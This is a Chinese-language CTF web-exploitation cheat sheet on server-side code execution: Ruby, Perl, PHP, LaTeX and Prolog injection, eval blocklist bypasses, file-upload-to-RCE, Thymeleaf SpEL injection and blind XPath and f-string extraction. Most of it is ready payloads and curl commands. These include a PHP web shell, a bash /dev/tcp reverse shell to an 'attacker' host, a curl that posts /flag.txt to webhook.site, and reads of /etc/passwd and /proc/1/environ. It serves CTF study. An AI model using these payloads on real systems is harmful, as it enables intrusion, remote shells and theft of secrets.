# CTF Web - 服务端代码执行与访问攻击

## 目录
- [Ruby 代码注入](#ruby-code-injection)
  - [instance_eval 逃逸](#instance_eval-breakout)
  - [绕过关键字黑名单](#bypassing-keyword-blocklists)
  - [数据外带](#exfiltration)
- [使用 Ruby ObjectSpace 内存扫描提取 Flag（Tokyo Westerns 2016）](#ruby-objectspace-memory-scanning-for-flag-extraction-tokyo-westerns-2016)
- [Perl open() RCE](#perl-open-rce)
- [LaTeX 注入 RCE（Hack.lu CTF 2012）](#latex-injection-rce-hacklu-ctf-2012)
- [服务端 JS eval 黑名单绕过](#server-side-js-eval-blocklist-bypass)
- [PHP preg_replace /e 修饰符 RCE（PlaidCTF 2014）](#php-preg_replace-e-modifier-rce-plaidctf-2014)
- [字符数限制下的 PHP 反引号 Eval（EasyCTF 2017）](#php-backtick-eval-under-character-limit-easyctf-2017)
- [PHP assert() 字符串求值注入（CSAW CTF 2016）](#php-assert-string-evaluation-injection-csaw-ctf-2016)
- [Prolog 注入（PoliCTF 2015）](#prolog-injection-polictf-2015)
- [作为时间预言机的 ReDoS](#redos-as-timing-oracle)
- [文件上传转 RCE 技术](#file-upload-to-rce-techniques)
  - [.htaccess 上传绕过](#htaccess-upload-bypass)
  - [PHP 日志投毒](#php-log-poisoning)
  - [Python .so 劫持（作者 Siunam）](#python-so-hijacking-by-siunam)
  - [Gogs 符号链接 RCE（CVE-2025-8110）](#gogs-symlink-rce-cve-2025-8110)
  - [ZipSlip + SQLi](#zipslip--sqli)
- [从 Cookie 进行 PHP 反序列化](#php-deserialization-from-cookies)
- [PHP extract() / register_globals 变量覆盖（SecuInside 2013）](#php-extract--register_globals-variable-overwrite-secuinside-2013)
- [XPath 盲注（BaltCTF 2013）](#xpath-blind-injection-baltctf-2013)
- [API 过滤器/查询参数注入](#api-filterquery-parameter-injection)
- [HTTP 响应头数据隐藏](#http-response-header-data-hiding)
- [WebSocket 批量赋值](#websocket-mass-assignment)
- [Thymeleaf SpEL SSTI + Spring FileCopyUtils WAF 绕过（ApoorvCTF 2026）](#thymeleaf-spel-ssti--spring-filecopyutils-waf-bypass-apoorvctf-2026)
- [通过 current(getallheaders()) 绕过 PHP eval() 函数正则（RCTF 2018）](#php-eval-function-regex-bypass-via-currentgetallheaders-rctf-2018)
- [Python f-string 格式化注入盲提取（Meepwn CTF Quals 2018）](#python-f-string-format-injection-blind-extraction-meepwn-ctf-quals-2018)

关于注入攻击（SQLi、SSTI、SSRF、XXE、命令注入、PHP 类型杂耍、PHP 文件包含），参见 [server-side.md](server-side.md)。关于反序列化攻击（Java、Pickle）和竞态条件，参见 [server-side-deser.md](server-side-deser.md)。关于特定 CVE 的漏洞利用、路径遍历绕过、Flask/Werkzeug 调试及其他高级技术，参见 [server-side-advanced.md](server-side-advanced.md)。

*另见：[server-side-exec-2.md](server-side-exec-2.md)，涵盖 SQLi 关键字碎片化绕过、SQL WHERE ORDER BY 绕过、通过 DNS 记录进行 SQL 注入、bash 花括号展开、Common Lisp reader 宏注入、PHP7 OPcache + LD_PRELOAD 绕过、wget 文件名技巧、tar 文件名注入、PNG/PHP 多态文件上传、编辑器备份文件泄露、date -f 文件读取、Apache mod_rewrite 绕过以及 PHP ReDoS 跳过代码。*

---

## Ruby 代码注入

### instance_eval 逃逸
```ruby
# Template: apply_METHOD('VALUE')
# Inject VALUE as: valid');PAYLOAD#
# Result: apply_METHOD('valid');PAYLOAD#')
```

### 绕过关键字黑名单
| 被拦截 | 替代方案 |
|---------|-------------|
| `File.read` | `Kernel#open` 或类辅助方法 |
| `File.write` | `open('path','w'){|f|f.write(data)}` |
| `system`/`exec` | `open('\|cmd')`, `%x[cmd]`, `Process.spawn` |
| `IO` | `Kernel#open` |

### 数据外带
```ruby
open('public/out.txt','w'){|f|f.write(read_file('/flag.txt'))}
# Or: Process.spawn("curl https://webhook.site/xxx -d @/flag.txt").tap{|pid| Process.wait(pid)}
```

**关键洞察：** Ruby 的 `instance_eval` 和 `Kernel#open` 是常见的注入汇聚点。当 `File`、`system` 或 `IO` 等关键字被拦截时，使用 `open('|cmd')` 或 `Process.spawn`——Ruby 有许多绕过简单黑名单的内置命令执行方式。

---

## 使用 Ruby ObjectSpace 内存扫描提取 Flag（Tokyo Westerns 2016）

在直接访问变量被拦截的 Ruby 沙箱挑战中，使用 `ObjectSpace.each_object` 扫描整个堆以查找 flag 字符串。

```ruby
# When you can't access the flag variable directly:
# Method 1: ObjectSpace heap scan
ObjectSpace.each_object(String) { |x| x[0..3] == "TWCT" and print x }

# Method 2: Monkey-patch to access private methods
# If object 'p' has private method 'flag':
def p.x; flag end; p.x

# Method 3: Use send() to bypass private visibility
p.send(:flag)

# Method 4: Use method() to get method object
p.method(:flag).call
```

**关键洞察：** Ruby 的 `ObjectSpace.each_object(String)` 遍历 Ruby 堆中每个存活的 String，包括存储在私有变量或内部状态中的字符串。按已知 flag 前缀过滤，即使没有直接引用也能提取 flag。

---

## Perl open() RCE
旧版双参数 `open()` 允许命令注入：
```perl
open(my $fh, $user_controlled_path);  # 2-arg open interprets mode chars
# Exploit: "|command_here" or "command|"
```

**关键洞察：** Perl 的双参数 `open()` 会将文件名本身中的模式字符加以解释。开头或结尾的管道符（`|`）会导致命令执行。任何以双参数形式打开用户提供文件名的 Perl CGI 或后端都存在 RCE 漏洞。

---

## LaTeX 注入 RCE（Hack.lu CTF 2012）

**模式：** 编译用户提供 LaTeX 的 Web 应用（PDF 生成服务、科学论文渲染器）允许通过带管道语法的 `\input` 执行命令。

**读取文件：**
```latex
\begingroup\makeatletter\endlinechar=\m@ne\everyeof{\noexpand}
\edef\x{\endgroup\def\noexpand\filecontents{\@@input"/etc/passwd" }}\x
\filecontents
```

**执行命令：**
```latex
\input{|"id"}
\input{|"ls /home/"}
\input{|"cat /flag.txt"}
```

**作为独立文档的完整 payload：**
```latex
\documentclass{article}
\begin{document}
{\catcode`_=12 \ttfamily
\input{|"ls /home/user/"}
}
\end{document}
```

**关键洞察：** LaTeX 的 `\input{|"cmd"}` 语法将 shell 命令输出直接管道进文档。内部宏 `\@@input` 读取文件而不调用 shell。使用 `\catcode` 调整来处理命令输出中的特殊字符（下划线、花括号）。

**检测：** 任何接受 `.tex` 输入的端点、PDF 预览/编译服务或 "render LaTeX" 功能。

---

## 服务端 JS eval 黑名单绕过

**通过括号表示法中的字符串拼接绕过：**
```javascript
row['con'+'structor']['con'+'structor']('return this')()
// Also: template literals, String.fromCharCode, reverse string
```

**关键洞察：** JavaScript `eval` 黑名单过滤 `require`、`process` 或 `constructor` 等关键字，可通过括号表示法中的字符串拼接绕过。`['con'+'structor']` 访问 `Function` 构造函数，它从字符串创建函数——等同于没有任何关键字可拦截的 `eval`。

---

## PHP preg_replace /e 修饰符 RCE（PlaidCTF 2014）

**模式：** PHP 的 `preg_replace()` 带 `/e` 修饰符时会将替换字符串作为 PHP 代码求值。结合对用户控制输入的 `unserialize()`，构造一个序列化对象，其属性会触发使用 `preg_replace("/pattern/e", "system('cmd')", ...)` 的代码路径。

```php
// Vulnerable code pattern:
preg_replace($pattern . "/e", $replacement, $input);
// If $replacement is attacker-controlled:
$replacement = 'system("cat /flag")';
```

**通过对象注入（POP 链）：**
```php
// Craft serialized object with OutputFilter containing /e pattern
$filter = new OutputFilter("/^./e", 'system("cat /flag")');
$cookie = serialize($filter);
// Send as cookie → unserialize triggers preg_replace with /e
```

**关键洞察：** `/e` 修饰符（在 PHP 5.5 中弃用，在 PHP 7.0 中移除）将 `preg_replace` 变为 eval 汇聚点。在针对 PHP 5.x 的 CTF 中，检查正则模式中的 `/e`。结合 `unserialize()`，可通过同时设置 pattern 和 replacement 的 POP gadget 链实现 RCE。

---

## 字符数限制下的 PHP 反引号 Eval（EasyCTF 2017）

**模式：** PHP 反引号运算符执行 shell 命令。当 `eval()` 输入有字符数限制时，反引号能以最少字符提供 shell 执行。

```php
// 11-character RCE via eval()
echo`cat *`;

// 8-character directory listing
echo`ls`;

// 10-character parameterized command execution
`$_GET[0]`;

// 12-character reverse shell trigger
`$_GET[x]`;
// Then pass the full command via GET parameter: ?x=bash -i >& /dev/tcp/attacker/4444 0>&1
```

**字符数对比：**
```text
echo`cat *`;              // 12 chars - read all files
echo`ls`;                 // 9 chars  - list directory
`$_GET[0]`;               // 11 chars - parameterized execution
system('id');             // 13 chars - standard approach
exec('id');               // 11 chars - also standard
```

**关键洞察：** PHP 反引号等价于 `shell_exec()`。当 `eval()` 输入有字符数限制时，`` echo`cmd` `` 能用少至 8 个字符提供 shell 执行。`$_GET[0]` 技巧将实际 payload 移到 URL 参数，实际上完全绕过字符限制，同时让 eval payload 保持最小。

---

## PHP assert() 字符串求值注入（CSAW CTF 2016）

PHP 的 `assert()` 会将字符串参数作为 PHP 代码求值。当用户输入被拼接到 assert() 中时，即可实现代码注入。

```php
// Vulnerable code pattern:
assert("strpos('$page', '..') === false");

// Injection payload via $page parameter:
// ' and die(show_source('templates/flag.php')) or '
// Results in: assert("strpos('' and die(show_source('templates/flag.php')) or '', '..') === false");

// URL: ?page=' and die(show_source('templates/flag.php')) or '
// Alternative payloads:
// ' and die(system('cat /flag')) or '
// '.die(highlight_file('config.php')).'
```

**关键洞察：** 带字符串参数的 PHP `assert()` 的作用类似 `eval()`。它在 PHP 7.2 中弃用，在 PHP 8.0 中移除，但遗留应用仍然存在漏洞。在源码中寻找 `assert()`（尤其是通过暴露的 `.git` 目录）。

---

## Prolog 注入（PoliCTF 2015）

**模式：** 服务将用户输入直接传入 Prolog 谓词调用。闭合原始谓词并注入额外的 Prolog 目标以执行命令。

```text
# Original query: hanoi(USER_INPUT)
# Injection: close hanoi(), chain exec()
3), exec(ls('/')), write('\n'
3), exec(cat('/flag')), write('\n'
```

**识别：** 包含 "Prolog initialisation failed" 或 "Operator expected" 的错误消息会暴露后端。SWI-Prolog 的 `exec/1` 和 `shell/1` 可执行系统命令。

**关键洞察：** Prolog 目标用 `,`（AND）串联。注入 `3), exec(cmd)` 可闭合原始谓词并追加任意 Prolog 目标。类似于 SQL 注入，但针对逻辑编程后端。还应检查 `process_create/3` 和 `read_file_to_string/3` 作为 `exec` 的替代。

---

## 作为时间预言机的 ReDoS

**模式（0xClinic）：** 将用户提供的正则与文件内容进行匹配。构造仅在某个字符匹配时才触发的指数级回溯正则。

```python
def leak_char(known_prefix, position):
    for c in string.printable:
        pattern = f"^{re.escape(known_prefix + c)}(a+)+$"
        start = time.time()
        resp = requests.post(url, json={"title": pattern})
        if time.time() - start > threshold:
            return c
```

**结合路径遍历**，目标为 `/proc/1/environ`（机密信息）、`/proc/self/cmdline`。

---

## 文件上传转 RCE 技术

**关键洞察：** 当你能控制文件扩展名（`.htaccess`、`.php`、`.so`）或上传路径（路径遍历）时，文件上传漏洞就会变成 RCE。尝试上传服务器配置文件（`.htaccess`）、共享库（`.so`），或在直接上传代码被拦截时使用日志投毒作为后备方案。

### .htaccess 上传绕过
1. 上传 `.htaccess`：`AddType application/x-httpd-php .lol`
2. 上传 `rce.lol`：`<?php system($_GET['cmd']); ?>`
3. 访问 `rce.lol?cmd=cat+flag.txt`

### PHP 日志投毒
1. 在 User-Agent 头部放入 PHP payload
2. 使用路径遍历包含：`....//....//....//var/log/apache2/access.log`

### Python .so 劫持（作者 Siunam）
1. 编译：`gcc -shared -fPIC -o auth.so malicious.c`，其中使用 `__attribute__((constructor))`
2. 通过路径遍历上传：`{"filename": "../utils/auth.so"}`
3. 删除 .pyc 以强制重新导入：`{"filename": "../utils/__pycache__/auth.cpython-311.pyc"}`

参考：https://siunam321.github.io/research/python-dirty-arbitrary-file-write-to-rce-via-writing-shared-object-files-or-overwriting-bytecode-files/

### Gogs 符号链接 RCE（CVE-2025-8110）
1. 创建仓库，`ln -s .git/config malicious_link`，推送
2. 通过 API 更新 `malicious_link` → 覆盖 `.git/config`
3. 注入包含反向 shell 的 `core.sshCommand`

### ZipSlip + SQLi
上传包含符号链接的 zip 用于文件读取，使用路径遍历进行文件写入。

---

## 从 Cookie 进行 PHP 反序列化
```php
O:8:"FilePath":1:{s:4:"path";s:8:"flag.txt";}
```
用 base64 编码的恶意序列化数据替换该 cookie。

**关键洞察：** 包含 base64 编码数据的 PHP cookie 很可能是 `unserialize()` 的目标。构造一个 `path` 属性指向 `flag.txt` 的序列化对象，或注入 POP 链以实现 RCE。先解码现有 cookie，以识别类名和属性结构。

---

## PHP extract() / register_globals 变量覆盖（SecuInside 2013）

**模式：** `extract($_GET)` 或 `extract($_POST)` 用用户提供的值覆盖 PHP 内部变量，从而实现数据库凭据注入、路径操纵或认证绕过。

```php
// Vulnerable pattern
if (!ini_get("register_globals")) extract($_GET);
// Attacker-controlled: $_BHVAR['db']['host'], $_BHVAR['path_layout'], etc.
```

```text
GET /?_BHVAR[db][host]=attacker.com&_BHVAR[db][user]=root&_BHVAR[db][pass]=pass
```

**关键洞察：** `extract()` 将数组键导入为局部变量。覆盖数据库连接参数以指向攻击者控制的 MySQL 服务器，然后返回精心构造的查询结果（文件路径、凭据等）。

**检测：** 在源码中搜索 `extract($_GET)`、`extract($_POST)`、`extract($_REQUEST)`。PHP `register_globals`（在 5.4 中移除）在全局范围内有相同效果。

---

## XPath 盲注（BaltCTF 2013）

**模式：** 由用户输入构造的 XPath 查询，可通过基于布尔或内容长度的预言机实现盲数据提取。

```text
-- Injection in sort/filter parameter:
1' and substring(normalize-space(../../../node()),1,1)='a' and '2'='2

-- Boolean detection: response length > threshold = true
-- Extract character by character:
for pos in range(1, 100):
    for c in string.printable:
        payload = f"1' and substring(normalize-space(../../../node()),{pos},1)='{c}' and '2'='2"
        if len(requests.get(url, params={'sort': payload}).text) > 1050:
            result += c; break
```

**关键洞察：** XPath 注入类似于 SQL 注入，但针对 XML 数据存储。`normalize-space()` 去除空白，`../../../` 遍历 XML 树。通过响应大小差异构建布尔预言机（为真的查询返回更多结果）。

---

## API 过滤器/查询参数注入

**模式（Poacher Supply Chain）：** API 接受 JSON filter。添加额外字段会暴露内部数据。
```bash
# UI sends: filter={"region":"all"}
# Inject:   filter={"region":"all","caseId":"*"}
# May return: case_detail, notes, proof codes
```

---

## HTTP 响应头数据隐藏

自定义响应头中的 proof/flag（例如 `x-archive-tag`、`x-flag`）：
```bash
curl -sI "https://target/api/endpoint?seed=<seed>"
curl -sv "https://target/api/endpoint" 2>&1 | grep -i "x-"
```

**关键洞察：** 隐藏于自定义 HTTP 响应头（例如 `x-flag`、`x-archive-tag`）中的 flag 和 proof 码在浏览器渲染的响应中不可见。始终使用 `curl -sI` 或浏览器开发者工具检查响应头，尤其是 API 端点。

---

## WebSocket 批量赋值
```json
{"username": "user", "isAdmin": true}
```
处理器不过滤字段 → 提权。

**关键洞察：** 直接将 JSON 属性映射到对象而不做白名单的 WebSocket 处理器会允许批量赋值。向 JSON payload 添加 `isAdmin`、`role` 或 `balance` 等特权字段——如果服务器未显式过滤它们，就会覆盖对应的对象属性。

---

## Thymeleaf SpEL SSTI + Spring FileCopyUtils WAF 绕过（ApoorvCTF 2026）

**模式（Sugar Heist）：** 带有 Thymeleaf 模板预览端点的 Spring Boot 应用。WAF 拦截标准文件 I/O 类（`Runtime`、`ProcessBuilder`、`FileInputStream`），但不拦截 Spring 框架工具类。

**攻击链：**
1. **批量赋值**获取管理员角色（在注册 JSON 中添加 `"role": "ADMIN"`）
2. 通过模板预览端点进行 **SpEL 注入**
3. 使用 `org.springframework.util.FileCopyUtils` 而非被拦截的类来 **绕过 WAF**

```bash
# Step 1: Register as admin via mass assignment
curl -X POST http://target/api/register \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"pass","email":"a@b.com","role":"ADMIN"}'

# Step 2: Directory listing via SpEL (java.io.File not blocked)
curl -X POST http://target/api/admin/preview \
  -H "Content-Type: application/json" \
  -H "X-Api-Token: <token>" \
  -d '{"template": "${T(java.util.Arrays).toString(new java.io.File(\"/app\").list())}"}'

# Step 3: Read flag using Spring FileCopyUtils + string concat to bypass WAF
curl -X POST http://target/api/admin/preview \
  -H "Content-Type: application/json" \
  -H "X-Api-Token: <token>" \
  -d '{"template": "${new java.lang.String(T(org.springframework.util.FileCopyUtils).copyToByteArray(new java.io.File(\"/app/fl\"+\"ag.txt\")))}"}'
```

**关键洞察：** Distroless 容器没有 shell（`/bin/sh`），即使没有 WAF，`Runtime.exec()` 也无用。Spring 的 `FileCopyUtils.copyToByteArray()` 读取文件而无需启动进程。字符串拼接（`"fl"+"ag.txt"`）可绕过 WAF 中的静态关键字匹配。

**备选 SpEL 文件读取 payload：**
```text
${T(org.springframework.util.StreamUtils).copyToString(new java.io.FileInputStream("/flag.txt"), T(java.nio.charset.StandardCharsets).UTF_8)}
${new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get("/flag.txt")))}
```

**检测：** 带有 `/api/admin/preview` 或类似模板渲染端点的 Spring Boot。响应中出现 Thymeleaf 错误消息。`X-Api-Token` 头部模式。

---

## 通过 current(getallheaders()) 绕过 PHP eval() 函数正则（RCTF 2018）

**模式（calc）：** PHP 沙箱在将用户输入传给 `eval()` 之前，会先用递归正则 `/[^\W_]+\((?R)?\)/` 验证字符串包含单个函数调用（标识符 + 括号）。过滤器拒绝下划线、字母前有数字以及多语句主体，从而毙掉了 `system($_GET[...])` 这类明显 payload。

**绕过：** `current(getallheaders())` 是单个裸函数调用表达式，可通过该正则。运行时它返回第一个 HTTP 头部的值——一个任意攻击者控制的字符串——随后可被传入第二个嵌套的 `eval` 或 `assert`。

```bash
curl "http://target/?cmd=eval(current(getallheaders()));" \
     -H "Zzz: system('cat /flag');"
```

- `getallheaders()` 返回请求头部的关联数组。
- `current()` 提取第一个元素（PHP 的头部顺序足够稳定，通过最先发送或使用在字母排序中胜出的 `Zzz` 这样的名称，可迫使你的头部位于索引 0）。
- 外层 `eval` 消费返回的字符串并执行它。

**关键洞察：** 任何仅检查表达式*形式*（函数名 + 括号）的正则过滤器，都可能被“返回值成为下一个 payload”的函数击破。重点关注读取攻击者可控存储的 PHP 函数（`getallheaders`、`get_defined_vars`、`file_get_contents('php://input')`、`current($_SERVER)`）——它们能让你将任意字符串偷渡过语法过滤器。

**参考：** RCTF 2018——writeup 10150

---

## Python f-string 格式化注入盲提取（Meepwn CTF Quals 2018）

**模式：** Python 3.6+ 应用在 f-string 模板（`f"... {user} ..."`）内对用户控制的内容求值。显式引号被过滤，因此 `{FLAG}` 返回 flag 的 `repr()`，但攻击者无法拼接字符串或以字符串参数调用函数。

**绕过——布尔短路 + 格式说明符：**
```python
# The f-string spec lets you use comparisons and arithmetic inside {}.
# `FLAG > 'c'` evaluates to True or False depending on lexicographic order.
# `True or 14` short-circuits to True; False triggers the fallback 14 which
# is then formatted as hex ('e'). This turns the template into a one-bit
# oracle that reveals 'FLAG[0] > c' per request.
payload = "{FLAG>'c' or 14:x}"
# Request returns "True" or "e" — the attacker reads one comparison bit.
```

迭代比较字符，对 `FLAG` 的每个字节进行二分搜索，而无需在模板之外发出任何被禁引号。

**关键洞察：** f-string 会在 `{}` 内求值完整的 Python 表达式。任何只检查外围源码的过滤器（例如“不允许引号、不允许 `__class__`”）都会失效，因为表达式可以使用已在作用域内的标识符、比较运算，以及格式说明符 `:x`/`:b`/`:c` 转换，将任意值变为攻击者可读的输出。当直接字符串操纵被禁止时，使用与既有常量或其他变量的比较，并逐位读取结果。

**参考：** Meepwn CTF Quals 2018——writeups 10433、10434

---

*另见：[server-side.md](server-side.md)，涵盖核心注入攻击（SQLi、SSTI、SSRF、XXE、命令注入、PHP 类型杂耍、PHP 文件包含）。*
